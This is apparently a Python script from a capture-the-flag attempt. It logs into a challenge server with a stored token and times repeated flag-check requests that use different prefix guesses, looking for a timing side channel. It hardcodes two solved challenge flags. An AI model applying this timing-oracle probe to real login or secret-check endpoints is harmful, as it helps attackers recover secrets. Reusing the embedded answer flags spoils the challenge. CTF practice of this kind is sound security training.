#!/usr/bin/env python3
import http.cookiejar
import json
import random
import statistics
import time
import urllib.error
import urllib.request
from pathlib import Path


BASE = "http://chal4.teagod.tech:6767"
HERE = Path(__file__).resolve().parent
TOKEN_FILE = HERE.parents[4] / ".token"
S2 = "NHNC{53c0nd_f14g_bu7_6767676767676767_41m057_501v3_7h3_ch41_k33p_g01ng_6767676767676767676767}"
S3 = "NHNC{y0u_c4n_3n73r_7h15_f14g_n0w_4nd_g37_7h3_f1n41_f14g_GG3Z0w0w0w0w0w0w0w0w0w0w0w0w0w0}"


class Client:
    def __init__(self):
        jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    def post(self, path, payload, timeout=12):
        req = urllib.request.Request(
            BASE + path,
            data=json.dumps(payload).encode(),
            method="POST",
            headers={"Content-Type": "application/json", "User-Agent": "attempt10-timing-characterize"},
        )
        t0 = time.perf_counter()
        try:
            with self.opener.open(req, timeout=timeout) as r:
                r.read()
                return r.status, time.perf_counter() - t0
        except urllib.error.HTTPError as e:
            e.read()
            return e.code, time.perf_counter() - t0


def main():
    c = Client()
    token = TOKEN_FILE.read_text().strip()
    status, dt = c.post("/api/auth/login", {"token": token})
    token = None
    print("TIMING10_LOGIN", status, round(dt, 4))
    cases = {
        "empty": "",
        "space": " ",
        "prefix_N": "N",
        "prefix_NH": "NH",
        "prefix_NHNC": "NHNC",
        "prefix_NHNC_brace": "NHNC{",
        "prefix_lower": "nhnc{",
        "stage2_in_slot1": S2,
        "stage3_in_slot1": S3,
        "long_wrong": "NHNC{" + "A" * 96 + "}",
    }
    labels = list(cases)
    rows = []
    for rep in range(6):
        random.Random(1000 + rep).shuffle(labels)
        for label in labels:
            status, dt = c.post("/api/flags/check", {"flag1": cases[label], "flag2": S2, "flag3": S3})
            rows.append((label, status, dt))
            print("SAMPLE", rep, label, status, f"{dt:.5f}")
            time.sleep(0.04)
    print("TIMING10_SUMMARY")
    for label in sorted(cases):
        vals = [dt for lab, status, dt in rows if lab == label and status == 200]
        print(label, "n", len(vals), "median", f"{statistics.median(vals):.5f}", "mean", f"{statistics.mean(vals):.5f}", "min", f"{min(vals):.5f}", "max", f"{max(vals):.5f}")


if __name__ == "__main__":
    main()
